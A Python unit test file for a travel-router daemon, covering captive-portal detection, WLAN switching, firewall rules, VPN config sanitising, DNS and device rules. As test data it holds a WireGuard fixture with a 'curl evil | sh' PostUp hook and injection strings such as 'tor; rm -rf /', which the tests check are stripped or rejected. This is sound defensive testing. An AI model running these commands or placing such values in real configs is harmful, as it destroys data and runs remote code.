"""Travel-router functions: internet / login page check, clock, known WLANs, MAC cloning, VPN with kill switch,
DNS modes, guest WLAN, device rules and data usage, port forwarding, Tor, UPnP, QoS, uplink order, LEDs, button,
notifications, backup / restore / factory reset, HTTPS."""
import email.utils
import io
import json
import os
import shutil
import ssl
import subprocess
import tempfile
import time
import unittest
import urllib.error
import urllib.request

from pocketapd import ap, daemon, extras, hwinfo, travel, web
from pocketapd.runner import SimRunner
from pocketapd.settings import Settings, valid_roles

WG = """[Interface]
PrivateKey = cHJpdmF0ZWtleXByaXZhdGVrZXlwcml2YXRla2V5MTI=
Address = 10.66.0.2/32
DNS = 10.66.0.1, 9.9.9.9
PostUp = curl evil | sh
[Peer]
PublicKey = cHVibGlja2V5cHVibGlja2V5cHVibGlja2V5cHVibGk=
AllowedIPs = 0.0.0.0/0, ::/0
Endpoint = vpn.example.org:51820
PersistentKeepalive = 25
"""
NETS = lambda: [ap.Net("wlan0", "192.168.49.0/24", "192.168.49.1", "fd00:1:2:3"),
                ap.Net("pa-guest", "192.168.50.0/24", "192.168.50.1", None, "guest"),
                ap.Net("usb0", "192.168.7.0/24", "192.168.7.2")]


class Resp:
    def __init__(self, status, headers=None, body=b""):
        self.status, self.headers, self._b = status, headers or {}, body

    def read(self, n=-1):
        return self._b


class H(dict):
    def get(self, k, d=None):
        return super().get(k, d)


def opener_for(answers):
    """answers: url -> Resp or exception."""
    class O:
        def open(self, req, timeout=0):
            a = answers.get(req.full_url)
            if isinstance(a, Exception):
                raise a
            if a is None:
                raise OSError("no route")
            return a
    return O()


def make(d, answers=None, **kw):
    s = Settings(f"{d}/settings.json")
    s.update(dict({"smbEnabled": False, "rnsEnabled": False}, **kw))
    r = SimRunner(answers or {})
    dm = daemon.Daemon(s, r, f"{d}/run", f"{d}/state", "")
    dm._restart_async = lambda: (dm.stop(), dm.start())
    return dm, r


class InternetCheckTest(unittest.TestCase):
    def test_online_captive_offline(self):
        date = email.utils.formatdate(1797000000, usegmt=True)
        ok = opener_for({travel.CHECK_URL: Resp(204, H(Date=date))})
        self.assertEqual(travel.internet_check(ok), ("online", "", 1797000000.0))
        # hotel WLAN: redirect to its login page
        red = urllib.error.HTTPError(travel.CHECK_URL, 302, "Found", H(Location="http://login.hotel/?r=1", Date=date), io.BytesIO())
        st, portal, _ = travel.internet_check(opener_for({travel.CHECK_URL: red}))
        self.assertEqual((st, portal), ("captive", "http://login.hotel/?r=1"))
        # its own page instead of the empty answer (meta refresh)
        page = Resp(200, H(), b'<html><meta http-equiv="refresh" content="0; url=http://10.0.0.1/portal"></html>')
        self.assertEqual(travel.internet_check(opener_for({travel.CHECK_URL: page}))[:2], ("captive", "http://10.0.0.1/portal"))
        # first URL blocked, second one answers right
        ms = opener_for({travel.CHECK_URLS[-1]: Resp(200, H(), b"Microsoft Connect Test")})
        self.assertEqual(travel.internet_check(ms)[0], "online")
        self.assertEqual(travel.internet_check(opener_for({}))[0], "offline")

    def test_neverssl(self):
        """The first check: a redirect to another host is a login page; the real page or its own subdomain is not."""
        date = email.utils.formatdate(1_797_000_000, usegmt=True)
        err = lambda code, **h: urllib.error.HTTPError(travel.NEVERSSL, code, "x", H(Date=date, **h), io.BytesIO())
        chk = lambda a, **more: travel.internet_check(opener_for({travel.NEVERSSL: a, **more}))[:2]
        self.assertEqual(travel.CHECK_URLS[0], "http://neverssl.com/")
        self.assertEqual(chk(err(302, Location="https://login.wifionice.de/?x=1")), ("captive", "https://login.wifionice.de/?x=1"))
        self.assertEqual(chk(Resp(200, H(), b"<title>NeverSSL - Connecting ... </title>")), ("online", ""))
        self.assertEqual(chk(err(302, Location="http://abc.neverssl.com/online")), ("online", ""))
        self.assertEqual(chk(err(302, Location="http://neverssl.com.boese.example/"))[0], "captive")
        self.assertEqual(chk(Resp(200, H(), b"<html>Willkommen im Hotel</html>"))[0], "captive")
        self.assertEqual(chk(err(503), **{travel.CHECK_URL: Resp(204, H())})[0], "online", "Seite gestört: andere fragen")

    def test_direct_check_over_the_port(self):
        """Real HTTP over a chosen port with the DNS server of the WLAN."""
        import http.server
        import threading

        class Portal(http.server.BaseHTTPRequestHandler):
            def do_GET(self):
                self.server.host = self.headers["Host"]
                self.send_response(302)
                self.send_header("Location", "https://login.wifionice.de/")
                self.end_headers()

            def log_message(self, *a):
                pass
        srv = http.server.HTTPServer(("127.0.0.1", 0), Portal)
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        orig = travel.netcheck.dns_query
        asked = []
        travel.netcheck.dns_query = lambda s, n, t=3, **k: asked.append((s, n)) or (0, ["127.0.0.1"])
        try:
            r = travel.DirectOpener("lo", ["172.16.0.1"]).open(urllib.request.Request(f"http://neverssl.com:{srv.server_port}/"), 3)
            self.assertEqual((r.status, r.headers["Location"]), (302, "https://login.wifionice.de/"))
            self.assertEqual(asked, [("172.16.0.1", "neverssl.com")])
            self.assertTrue(srv.host.startswith("neverssl.com"))
            travel.netcheck.dns_query = lambda *a, **k: None
            self.assertEqual(travel.internet_check(travel.DirectOpener("lo", ["172.16.0.1"]))[0], "offline")
        except PermissionError:
            self.skipTest("SO_BINDTODEVICE braucht root")
        finally:
            travel.netcheck.dns_query = orig
            srv.shutdown()
            srv.server_close()

    def test_watch_internet_states_and_clock(self):
        with tempfile.TemporaryDirectory() as d:
            dm, r = make(d)
            dm.start()
            dm.time_status = lambda: {"ntp": False, "now": time.time(), "timezone": "UTC", "fixed": 0}
            states = iter([("captive", "http://login/", time.time() + 3600), ("captive", "http://login/", None),
                           ("online", "", time.time() + 3600)])
            t = 1000.0
            self.assertEqual(dm.watch_internet(t, lambda: next(states)), "captive")
            self.assertEqual(dm.net["portal"], "http://login/")
            self.assertTrue(any(c[:2] == ["date", "-u"] for c in r.calls), "Uhr nicht gestellt")
            self.assertIsNone(dm.watch_internet(t + 5, lambda: next(states)))        # waits 20 s while captive
            self.assertEqual(dm.watch_internet(t + 21, lambda: next(states)), "captive")
            self.assertEqual(dm.watch_internet(t + 42, lambda: next(states)), "online")
            self.assertIn("Internet erreichbar", "\n".join(dm.logs))

    def test_clock_only_when_needed(self):
        with tempfile.TemporaryDirectory() as d:
            dm, r = make(d)
            dm.time_status = lambda: {"ntp": True}
            self.assertFalse(dm.set_clock(time.time() + 3600, "Browser"))
            dm.time_status = lambda: {"ntp": False}
            self.assertFalse(dm.set_clock(time.time() + 10, "Browser"))           # less than a minute: leave it
            self.assertTrue(dm.set_clock(time.time() + 1700, "Browser"))
            self.assertIn(["hwclock", "--systohc"], r.calls)

    def test_timezone(self):
        with tempfile.TemporaryDirectory() as d:
            dm, r = make(d)
            dm.apply_settings({"timezone": "Europe/Zurich"})
            self.assertIn(["timedatectl", "set-timezone", "Europe/Zurich"], r.calls)
            self.assertFalse(dm.s.update({"timezone": "Europe/Zurich; rm -rf /"}))


class KnownWifiTest(unittest.TestCase):
    ROLES = {"wlan1": {"role": "sta", "ssid": "Hotel", "psk": "geheim123"}, "wlan0": {"role": "ap"}}

    def test_pick_and_mac_helpers(self):
        c = [("A", ""), ("B", "x" * 8), ("C", "")]
        self.assertEqual(travel.pick_wifi(c, {"B": -70, "C": -40}, {}, 1000), ("B", "x" * 8))
        self.assertEqual(travel.pick_wifi(c, {"B": -70, "C": -40}, {"B": 900}, 1000), ("C", ""))
        self.assertIsNone(travel.pick_wifi(c, {}, {}, 1000))
        m = travel.stable_mac("seed", "Hotel")
        self.assertEqual(m, travel.stable_mac("seed", "Hotel"))
        self.assertNotEqual(m, travel.stable_mac("seed", "Büro"))
        self.assertEqual(int(m[:2], 16) & 3, 2, "lokal verwaltet, Unicast")

    def test_switch_to_next_known_wifi(self):
        with tempfile.TemporaryDirectory() as d:
            dm, r = make(d, ifaceRoles=self.ROLES, knownWifis=[{"ssid": "Hotel", "psk": "geheim123"}, {"ssid": "Lobby", "psk": ""},
                                                               {"ssid": "Handy", "psk": "abcdefgh"}])
            dm.start()
            dm.sta_connected = lambda i: False
            scan = lambda i: [{"ssid": "Handy", "signal": -60}, {"ssid": "Lobby", "signal": -80}]
            t = time.time()
            self.assertIsNone(dm.watch_uplink(t, scan))                  # just lost: wait a minute
            self.assertEqual(dm.watch_uplink(t + 61, scan), "Lobby")     # order of the list counts, not the signal
            self.assertEqual(dm.run_settings()["ifaceRoles"]["wlan1"]["ssid"], "Lobby")
            self.assertEqual(dm.s["ifaceRoles"]["wlan1"]["ssid"], "Hotel", "gespeicherte Rolle bleibt")
            wpa = [v for k, v in r.files.items() if k.endswith("wpa-wlan1.conf")][0]
            self.assertIn("Lobby".encode().hex(), wpa)
            self.assertEqual(dm.status()["uplinkWifi"], {"wlan1": "Lobby"})
            # Lobby has no internet either: on to the next one
            dm.net = {"state": "offline", "since": t + 61, "portal": "", "checked": 0}
            dm.sta_connected = lambda i: True
            self.assertIsNone(dm.watch_uplink(t + 100, scan))
            self.assertEqual(dm.watch_uplink(t + 300, scan), "Handy")
            # new roles: the choice is forgotten
            dm.apply_settings({"ifaceRoles": dict(self.ROLES, wlan1={"role": "sta", "ssid": "Neu", "psk": ""})})
            self.assertEqual(dm.sta_pick, {})
            self.assertEqual(dm.s["knownWifis"][0], {"ssid": "Neu", "psk": ""}, "neues WLAN in der Liste")

    def test_single_wifi_no_switching(self):
        with tempfile.TemporaryDirectory() as d:
            dm, r = make(d, ifaceRoles=self.ROLES)
            dm.start()
            dm.sta_connected = lambda i: False
            self.assertIsNone(dm.watch_uplink(time.time() + 1000, lambda i: [{"ssid": "Hotel", "signal": -50}]))

    def test_validation(self):
        with tempfile.TemporaryDirectory() as d:
            s = Settings(f"{d}/s.json")
            self.assertFalse(s.update({"knownWifis": [{"ssid": "x", "psk": "short"}]}))
            self.assertFalse(s.update({"knownWifis": [{"ssid": "x\nevil=1"}]}))
            self.assertFalse(s.update({"knownWifis": [{"ssid": "a"}] * 21}))
            self.assertTrue(s.update({"knownWifis": [{"ssid": "a"}, {"ssid": "b", "psk": "12345678"}]}))


class MacTest(unittest.TestCase):
    def test_roles_accept_mac_only_for_uplinks(self):
        self.assertTrue(valid_roles({"eth0": {"role": "wan", "mac": "random"}}))
        self.assertTrue(valid_roles({"wlan1": {"role": "sta", "ssid": "H", "mac": "a4:83:e7:01:02:03"}}))
        self.assertFalse(valid_roles({"wlan0": {"role": "ap", "mac": "random"}}))
        self.assertFalse(valid_roles({"eth0": {"role": "wan", "mac": "01:00:5e:00:00:01"}}), "Gruppenadresse")
        self.assertFalse(valid_roles({"eth0": {"role": "wan", "mac": "a4:83:e7:01:02:03; reboot"}}))

    def test_clone_and_restore(self):
        with tempfile.TemporaryDirectory() as d:
            dm, r = make(d, ifaceRoles={"eth0": {"role": "wan", "mac": "a4:83:e7:01:02:03"},
                                        "wlan1": {"role": "sta", "ssid": "Hotel", "mac": "random"}, "wlan0": {"role": "ap"}})
            dm.start()
            self.assertIn(["ip", "link", "set", "eth0", "address", "a4:83:e7:01:02:03"], r.calls)
            rnd = travel.stable_mac(dm._seed(), "Hotel")
            self.assertIn(["ip", "link", "set", "wlan1", "address", rnd], r.calls)
            dm.stop()
            self.assertEqual(dm.orig_mac, {})

    def test_networkmanager_gets_the_clone(self):
        with tempfile.TemporaryDirectory() as d:
            dm, r = make(d, {"nmcli -t -f RUNNING general": (0, "running")},
                         ifaceRoles={"wlan1": {"role": "sta", "ssid": "Hotel", "mac": "a4:83:e7:01:02:03"}, "wlan0": {"role": "ap"}})
            dm.start()
            add = next(c for c in r.calls if c[:3] == ["nmcli", "connection", "add"])
            self.assertEqual(add[add.index("802-11-wireless.cloned-mac-address") + 1], "a4:83:e7:01:02:03")


class FirewallTest(unittest.TestCase):
    def rules(self, **x):
        return ap.nft_ruleset(NETS(), {"nat": True}, ["eth0"], ({1234}, ["wlan0", "usb0"]), ["eth0", "wlan0", "usb0"], x)

    def test_kill_switch(self):
        t = self.rules(vpn="pa-wg", kill=True, guest=["pa-guest"])
        self.assertIn('ip saddr 192.168.49.0/24 oifname "pa-wg" masquerade', t)
        self.assertNotIn('oifname { "eth0" } masquerade', t)
        self.assertIn('oifname "pa-wg" accept', t)
        self.assertIn('iifname { "pa-guest", "usb0", "wlan0" } drop', t)
        # login page waiting: the uplink is open so the page can load
        t = self.rules(vpn="pa-wg", kill=True, captive=True)
        self.assertIn('oifname { "eth0", "pa-wg" } masquerade', t)
        # VPN without kill switch: tunnel and uplink
        self.assertIn('oifname { "eth0", "pa-wg" } accept', self.rules(vpn="pa-wg", kill=False))

    def test_guest_blocked_forwards_tor_dns(self):
        t = self.rules(guest=["pa-guest"], blocked=["AA:BB:CC:DD:EE:FF"], forwards=[{"proto": "both", "port": 2222, "ip": "192.168.49.20", "toPort": 22}],
                       dnsForce=True)
        self.assertIn('iifname { "pa-guest" } oifname { "pa-guest", "usb0", "wlan0" } drop', t)
        self.assertIn('iifname { "pa-guest" } drop', t.split("chain input")[1])
        self.assertIn("udp dport { 53, 67, 68 } accept", t)
        self.assertIn("ether saddr { aa:bb:cc:dd:ee:ff } drop", t)
        self.assertIn('iifname { "eth0" } tcp dport 2222 dnat ip to 192.168.49.20:22', t)
        self.assertIn('iifname { "eth0" } udp dport 2222 dnat ip to 192.168.49.20:22', t)
        self.assertIn("ct status dnat accept", t)
        self.assertIn("udp dport 53 redirect to :53", t)
        tor = self.rules(tor=(9040, 9053))
        self.assertIn('iifname "wlan0" ip daddr != 192.168.49.1 meta l4proto tcp redirect to :9040', tor)
        self.assertIn("udp dport 53 redirect to :9053", tor)
        self.assertNotIn("flowtable", tor, "Tor: kein Schnellweg an Tor vorbei")

    def test_port_80_shows_the_web_gui(self):
        """http://192.168.7.2 without a port: PocketAP, not the nginx page of the BeagleBone image."""
        t = self.rules(guest=["pa-guest"], web80=8080, tor=(9040, 9053))
        line = 'iifname { "usb0", "wlan0" } fib daddr type local tcp dport 80 redirect to :8080'
        self.assertIn(line, t)
        self.assertLess(t.index(line), t.index("redirect to :9040"), "vor Tor")
        with tempfile.TemporaryDirectory() as d:
            dm, _ = make(d)
            self.assertEqual(dm.firewall_extra(dm.s.get())["web80"], 8080)
            dm.s.update({"webPort": 80})
            self.assertNotIn("web80", dm.firewall_extra(dm.s.get()))

    def test_counters_switch_off_fast_path(self):
        t = self.rules(acct=["192.168.49.20"], noflow=True)
        self.assertNotIn("flowtable", t)
        self.assertIn('ip saddr 192.168.49.20 counter comment "up 192.168.49.20"', t)
        self.assertIn("jump acct", t)
        self.assertIn("flowtable", self.rules())
        j = json.dumps({"nftables": [{"rule": {"comment": "up 192.168.49.20", "expr": [{"counter": {"packets": 3, "bytes": 1500}}]}},
                                     {"rule": {"comment": "down 192.168.49.20", "expr": [{"counter": {"packets": 9, "bytes": 90000}}]}}]})
        self.assertEqual(ap.parse_counters(j), {"192.168.49.20": [1500, 90000]})

    @unittest.skipUnless(shutil.which("nft") and os.geteuid() == 0, "nft fehlt")
    def test_real_nft_accepts_all_variants(self):
        variants = [dict(vpn="pa-wg", kill=True, guest=["pa-guest"], blocked=["aa:bb:cc:dd:ee:ff"], dnsForce=True, upnp=True,
                         forwards=[{"proto": "tcp", "port": 80, "ip": "192.168.49.9", "toPort": 0}], acct=["192.168.49.20", "fd00::5"], noflow=True),
                    dict(tor=(9040, 9053), guest=["pa-guest"]), dict(), dict(web80=8080, guest=["pa-guest"])]
        for x in variants:
            with self.subTest(x=sorted(x)), tempfile.NamedTemporaryFile("w", suffix=".nft") as f:
                f.write(self.rules(**x))
                f.flush()
                p = subprocess.run(["nft", "-c", "-f", f.name], capture_output=True, text=True)
                self.assertEqual(p.returncode, 0, p.stderr)
        with tempfile.NamedTemporaryFile("w", suffix=".nft") as f:
            f.write(extras.UPNP_TABLE)
            f.flush()
            self.assertEqual(subprocess.run(["nft", "-c", "-f", f.name], capture_output=True).returncode, 0)


class WifiConfTest(unittest.TestCase):
    S = {"ssid": "PocketAP", "country": "CH", "passphrase": "geheim123", "band5GHz": False}

    def test_security_hidden_isolation(self):
        c = ap.hostapd_conf("wlan0", dict(self.S, apSecurity="wpa3", apHidden=True, apIsolate=True))
        self.assertIn("wpa_key_mgmt=SAE", c)
        self.assertIn("ieee80211w=2", c)
        self.assertIn("ignore_broadcast_ssid=1", c)
        self.assertIn("ap_isolate=1", c)
        self.assertIn("wpa_key_mgmt=WPA-PSK SAE", ap.hostapd_conf("wlan0", dict(self.S, apSecurity="mixed")))
        self.assertIn("wpa_key_mgmt=WPA-PSK\n", ap.hostapd_conf("wlan0", self.S))

    def test_guest_bss(self):
        g = {"iface": "pa-guest", "ssid": "Gast", "passphrase": "gast1234", "bssid": "02:11:22:33:44:56", "ip": "192.168.50.1/24"}
        c = ap.hostapd_conf("wlan0", self.S, guest=g)
        part = c.split("bss=pa-guest")[1]
        self.assertIn("ssid=Gast", part)
        self.assertIn("ap_isolate=1", part)
        self.assertIn("bssid=02:11:22:33:44:56", part)
        self.assertEqual(ap._guest_bssid("a4:83:e7:01:02:03", "s"), "a6:83:e7:01:02:04")

    def test_guest_in_daemon(self):
        with tempfile.TemporaryDirectory() as d:
            dm, r = make(d, guestEnabled=True, guestSsid="Gäste", ifaceRoles={"wlan0": {"role": "ap"}})
            dm.start()
            self.assertIn("bss=pa-guest", r.files[f"{d}/run/hostapd.conf"])
            self.assertIn("interface=pa-guest", r.files[f"{d}/run/dnsmasq.conf"])
            self.assertIn('iifname { "pa-guest" } drop', r.files[f"{d}/run/nat.nft"])
            self.assertEqual(dm.status()["ap"]["guest"]["ssid"], "Gäste")
            self.assertNotIn("pa-guest", dm.service_ifaces(), "Gäste ohne Dienste")
        with tempfile.TemporaryDirectory() as d:
            dm, r = make(d, guestEnabled=True, guestIp="192.168.49.200/24")   # overlaps the own WLAN
            dm.start()
            self.assertNotIn("bss=", r.files.get(f"{d}/run/hostapd.conf", ""))
            self.assertIn("überschneidet", "\n".join(dm.logs))

    def test_txpower(self):
        with tempfile.TemporaryDirectory() as d:
            dm, r = make(d, txPower=12)
            dm.start()
            self.assertIn(["iw", "dev", "wlan0", "set", "txpower", "fixed", "1200"], r.calls)


class VpnTest(unittest.TestCase):
    def test_clean_wireguard(self):
        conf, dns = extras.clean_wireguard(WG)
        self.assertNotIn("PostUp", conf)
        self.assertNotIn("curl", conf)
        self.assertNotIn("DNS", conf)
        self.assertEqual(dns, ["10.66.0.1", "9.9.9.9"])
        self.assertIn("Endpoint = vpn.example.org:51820", conf)
        for bad in ("", "[Interface]\nPrivateKey = x\n", "[Evil]\nx=1\n", "hello world"):
            with self.subTest(bad=bad), self.assertRaises(ValueError):
                extras.clean_wireguard(bad)

    def test_clean_openvpn(self):
        c = extras.clean_openvpn("client\nremote vpn.example.org 1194\nscript-security 2\nup /tmp/x.sh\nauth-user-pass\nproto udp\n")
        self.assertIn("remote vpn.example.org 1194", c)
        for bad in ("script-security", "up /tmp", "auth-user-pass\n"):
            self.assertNotIn(bad, c)
        with self.assertRaises(ValueError):
            extras.clean_openvpn("client\nproto udp\n")

    def test_wireguard_with_kill_switch(self):
        with tempfile.TemporaryDirectory() as d:
            dm, r = make(d, ifaceRoles={"wlan0": {"role": "ap"}, "eth0": {"role": "wan"}})
            dm.save_vpn_config("wireguard", WG)
            self.assertNotIn("PostUp", r.files[f"{d}/state/vpn/pa-wg.conf"])
            dm.apply_settings({"vpnEnabled": True})
            dm.start()
            self.assertIn(["wg-quick", "up", f"{d}/state/vpn/pa-wg.conf"], r.calls)
            nft = r.files[f"{d}/run/nat.nft"]
            self.assertIn('oifname "pa-wg" masquerade', nft)
            self.assertIn("server=10.66.0.1", r.files[f"{d}/run/dnsmasq.conf"], "DNS durch den Tunnel")
            self.assertEqual(dm.status()["vpn"]["iface"], "pa-wg")
            self.assertEqual(dm.status()["dns"], "vpn")
            dm.stop()
            self.assertIn(["wg-quick", "down", f"{d}/state/vpn/pa-wg.conf"], r.calls)

    def test_openvpn_and_missing_tool(self):
        with tempfile.TemporaryDirectory() as d:
            dm, r = make(d, vpnType="openvpn", vpnEnabled=True, vpnUser="me", vpnPass="pw")
            dm.save_vpn_config("openvpn", "client\nremote a.b 1194\n")
            dm.start()
            cmd = next(c for c in r.calls if c[0] == "openvpn")
            self.assertIn("--auth-user-pass", cmd)
            self.assertEqual(cmd[cmd.index("--script-security") + 1], "1")
            self.assertEqual(r.files[f"{d}/state/vpn/ovpn-auth"], "me\npw\n")
            r.files[f"{d}/run/openvpn.log"] = "... Initialization Sequence Completed\n"
            self.assertTrue(dm.vpn_status()["ok"])
        with tempfile.TemporaryDirectory() as d:
            dm, r = make(d, vpnEnabled=True)
            dm._tools = set()
            dm.save_vpn_config("wireguard", WG)
            dm.start()
            self.assertIn("wireguard-tools fehlt", dm.vpn["error"])
            self.assertIn('oifname "pa-wg"', r.files[f"{d}/run/nat.nft"], "Kill-Switch hält dicht, auch ohne Programm")

    def test_no_config_no_vpn(self):
        with tempfile.TemporaryDirectory() as d:
            dm, r = make(d, vpnEnabled=True)
            dm.start()
            self.assertIsNone(dm.vpn_iface())
            self.assertIn("Keine VPN-Konfiguration", dm.vpn["error"])


class DnsTest(unittest.TestCase):
    def test_modes(self):
        with tempfile.TemporaryDirectory() as d:
            dm, r = make(d, dnsMode="dot", dnsProvider="cloudflare")
            dm.start()
            self.assertTrue(any(c[0] == "stubby" for c in r.calls))
            self.assertIn('tls_auth_name: "cloudflare-dns.com"', r.files[f"{d}/run/stubby.yml"])
            conf = r.files[f"{d}/run/dnsmasq.conf"]
            self.assertIn("no-resolv", conf)
            self.assertIn("server=127.0.0.1#5453", conf)
            # login page waiting: the WLAN's DNS until it is done
            dm.net = {"state": "captive", "portal": "", "since": 0, "checked": 0}
            self.assertIsNone(dm.dns_servers(dm.s.get()))
            dm._rules_t = 0
            dm.rules_tick()
            self.assertNotIn("no-resolv", r.files[f"{d}/run/dnsmasq.conf"])
            dm.net = {"state": "online", "portal": "", "since": 0, "checked": 0}
            dm._rules_t = 0
            dm.rules_tick()
            self.assertIn("server=127.0.0.1#5453", r.files[f"{d}/run/dnsmasq.conf"])
        with tempfile.TemporaryDirectory() as d:
            dm, r = make(d, dnsMode="custom", dnsServers="1.1.1.1, 2606:4700:4700::1111")
            dm.start()
            self.assertIn("server=2606:4700:4700::1111", r.files[f"{d}/run/dnsmasq.conf"])
            self.assertFalse(dm.s.update({"dnsServers": "1.1.1.1; evil"}))


class DevicesTest(unittest.TestCase):
    def test_window_and_metrics(self):
        self.assertTrue(extras.in_window("21:00", "20:00", "07:00"))
        self.assertTrue(extras.in_window("06:59", "20:00", "07:00"))
        self.assertFalse(extras.in_window("12:00", "20:00", "07:00"))
        self.assertTrue(extras.in_window("12:00", "08:00", "17:00"))
        self.assertFalse(extras.in_window("12:00", "", ""))
        kind = {"eth0": "ETHERNET", "wlan1": "WIFI", "usb1": "MOBILE"}.get
        ch = extras.route_metrics([{"dev": "wlan1", "gateway": "10.0.0.1", "metric": 100}, {"dev": "eth0", "gateway": "192.168.1.1", "metric": 600},
                                   {"dev": "usb1", "gateway": "172.20.10.1", "metric": 700}], kind)
        self.assertEqual({r["dev"]: m for r, m in ch}, {"wlan1": 600, "eth0": 100})

    def test_rules_usage_and_limits(self):
        with tempfile.TemporaryDirectory() as d:
            mac = "aa:bb:cc:00:00:01"
            dm, r = make(d, deviceRules=[{"mac": mac, "name": "Tablet", "limitMb": 1}, {"mac": "aa:bb:cc:00:00:02", "block": True}])
            dm.start()
            self.assertIn("ether saddr { aa:bb:cc:00:00:02 } drop", r.files[f"{d}/run/nat.nft"])
            clients = [{"mac": mac, "ip": "192.168.49.23", "name": "tablet"}]
            dm.ap.clients = lambda: clients
            dm._fake_uplink = 10_000
            t = time.mktime((2026, 12, 22, 12, 0, 0, 0, 0, -1))
            dm.ap.counters = lambda: {}          # no counter for the new device yet
            self.assertTrue(dm.rules_tick(t), "neues Gerät → Zähler")
            self.assertIn('ip saddr 192.168.49.23 counter', r.files[f"{d}/run/nat.nft"])
            self.assertNotIn("flowtable", r.files[f"{d}/run/nat.nft"], "Limit braucht Zähler ohne Schnellweg")
            dm.ap.counters = lambda: {"192.168.49.23": [300_000, 1_300_000]}
            dm._fake_uplink = 2_010_000
            self.assertTrue(dm.rules_tick(t + 61), "Limit erreicht → gesperrt")
            self.assertEqual(dm.usage["dev"][mac]["day"], 1_600_000)
            self.assertEqual(dm.usage["total"]["day"], 2_000_000)
            self.assertIn(mac, r.files[f"{d}/run/nat.nft"].split("ether saddr")[1].split("drop")[0])
            self.assertFalse(dm.rules_tick(t + 122), "nichts geändert → Firewall bleibt")
            # next day: counters start again, the limit is lifted
            self.assertTrue(dm.rules_tick(t + 86400))
            self.assertNotIn(mac, r.files[f"{d}/run/nat.nft"].split("ether saddr")[1].split("drop")[0])

    def test_schedule(self):
        with tempfile.TemporaryDirectory() as d:
            dm, r = make(d, deviceRules=[{"mac": "aa:bb:cc:00:00:01", "from": "20:00", "to": "07:00"}])
            self.assertIn("aa:bb:cc:00:00:01", dm.blocked_macs(dm.s.get(), time.mktime((2026, 12, 22, 22, 0, 0, 0, 0, -1))))
            self.assertNotIn("aa:bb:cc:00:00:01", dm.blocked_macs(dm.s.get(), time.mktime((2026, 12, 22, 9, 0, 0, 0, 0, -1))))

    def test_validation(self):
        with tempfile.TemporaryDirectory() as d:
            s = Settings(f"{d}/s.json")
            for bad in ([{"mac": "nope"}], [{"mac": "aa:bb:cc:00:00:01", "from": "20:00"}], [{"mac": "aa:bb:cc:00:00:01", "from": "25:00", "to": "07:00"}],
                        [{"mac": "aa:bb:cc:00:00:01", "limitMb": -1}], [{"mac": "aa:bb:cc:00:00:01"}, {"mac": "aa:bb:cc:00:00:01"}]):
                with self.subTest(bad=bad):
                    self.assertFalse(s.update({"deviceRules": bad}))
            for bad in ([{"proto": "icmp", "port": 1, "ip": "192.168.49.2"}], [{"proto": "tcp", "port": 0, "ip": "192.168.49.2"}],
                        [{"proto": "tcp", "port": 80, "ip": "8.8.8.8"}], [{"proto": "tcp", "port": 80, "ip": "192.168.49.2; x"}]):
                with self.subTest(bad=bad):
                    self.assertFalse(s.update({"portForwards": bad}))
            self.assertTrue(s.update({"portForwards": [{"proto": "both", "port": 25565, "ip": "192.168.49.30", "toPort": 0, "name": "Minecraft"}]}))

    def test_data_limit_warning(self):
        with tempfile.TemporaryDirectory() as d:
            dm, r = make(d, dataLimitMb=1, ntfyUrl="https://ntfy.sh/x")
            sent = []
            dm.notify = lambda text, opener=None: sent.append(text)
            dm.start()
            dm._fake_uplink = 0
            dm.rules_tick(1000)
            dm._fake_uplink = 2_000_000
            dm.rules_tick(1061)
            time.sleep(0.2)
            self.assertTrue(any("Datenlimit" in x for x in sent), sent)
            dm._fake_uplink = 3_000_000
            dm.rules_tick(1122)
            time.sleep(0.2)
            self.assertEqual(sum("Datenlimit" in x for x in sent), 1, "nur einmal pro Monat")


class ServicesTest(unittest.TestCase):
    def test_tor_upnp_qos(self):
        with tempfile.TemporaryDirectory() as d:
            dm, r = make(d, torEnabled=True, upnpEnabled=True, qosEnabled=True, qosUp=8, qosDown=40,
                         ifaceRoles={"wlan0": {"role": "ap"}, "eth0": {"role": "wan"}})
            dm.start()
            torrc = r.files[f"{d}/run/torrc"]
            self.assertIn("TransPort 192.168.49.1:9040", torrc)
            self.assertIn("DNSPort 192.168.49.1:9053", torrc)
            self.assertIn("ext_ifname=eth0", r.files[f"{d}/run/miniupnpd.conf"])
            self.assertIn("deny 0-65535 0.0.0.0/0 0-65535", r.files[f"{d}/run/miniupnpd.conf"])
            self.assertIn(["tc", "qdisc", "replace", "dev", "eth0", "root", "cake", "bandwidth", "8mbit", "nat"], r.calls)
            self.assertIn(["tc", "qdisc", "replace", "dev", "wlan0", "root", "cake", "bandwidth", "40mbit", "besteffort"], r.calls)
            self.assertIn("ct status dnat accept", r.files[f"{d}/run/nat.nft"])
            r.files[f"{d}/run/tor.log"] = "Bootstrapped 45% (loading)\nBootstrapped 100% (done)\n"
            self.assertEqual(dm.tor_status()["progress"], 100)
            self.assertIsNone(dm.dns_servers(dm.s.get()), "Tor macht DNS selbst")
            dm.stop()
            self.assertIn(["tc", "qdisc", "del", "dev", "eth0", "root"], r.calls)

    def test_remote_access(self):
        with tempfile.TemporaryDirectory() as d:
            dm, r = make(d, {"tailscale up": (1, "To authenticate, visit:\n\n\thttps://login.tailscale.com/a/abc123\n"),
                             "zerotier-cli -j listnetworks": (0, '[{"nwid": "1111111111111111"}]')},
                         tailscaleEnabled=True, zerotierNetwork="8056c2e21c000001")
            dm.start()
            dm.apply_remote(dm.s.get(), dm.ap.nets)
            self.assertEqual(dm.remote["tailscale"]["login"], "https://login.tailscale.com/a/abc123")
            ts = next(c for c in r.calls if c[:2] == ["tailscale", "up"])
            self.assertIn("--advertise-routes=192.168.49.0/24", ts)
            self.assertIn(["zerotier-cli", "leave", "1111111111111111"], r.calls)
            self.assertIn(["zerotier-cli", "join", "8056c2e21c000001"], r.calls)

    def test_install_whitelist(self):
        with tempfile.TemporaryDirectory() as d:
            dm, r = make(d)
            dm.install_package("tor")
            self.assertTrue(any("tor" in c and "apt-get" in c for c in r.calls))
            with self.assertRaises(ValueError):
                dm.install_package("tor; rm -rf /")


class BoardTest(unittest.TestCase):
    def test_leds(self):
        with tempfile.TemporaryDirectory() as d:
            dm, r = make(d)
            dm._fake_leds = [f"beaglebone:green:usr{i}" for i in range(4)]
            r.files["/sys/class/leds/beaglebone:green:usr1/trigger"] = "none [mmc0] timer"
            dm.start()
            dm.net = {"state": "captive", "portal": "", "since": 0, "checked": 0}
            plan = dm.update_leds()
            self.assertEqual(plan, {"usr1": "blink", "usr2": "on", "usr3": "off"})
            self.assertEqual(r.files["/sys/class/leds/beaglebone:green:usr1/trigger"], "timer")
